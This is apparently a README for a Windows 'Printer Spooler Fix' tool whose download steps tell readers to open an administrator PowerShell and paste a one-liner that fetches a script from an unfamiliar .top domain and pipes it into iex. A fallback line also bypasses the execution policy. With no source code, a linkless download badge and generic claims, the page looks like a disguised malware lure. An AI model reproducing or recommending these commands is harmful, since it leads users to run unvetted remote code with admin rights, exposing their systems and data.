# Printer Spooler Fix Repair Fix Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Printer%20Spooler%20Fix-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Printer Spooler Fix">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Restore missing audio devices and drivers
- Fix mic/webcam not detected after updates
- Re-enable Bluetooth pairing and services
- Clear spooler and peripheral driver conflicts
- Return devices to Device Manager working state

## License

MIT. See `LICENSE.txt`.
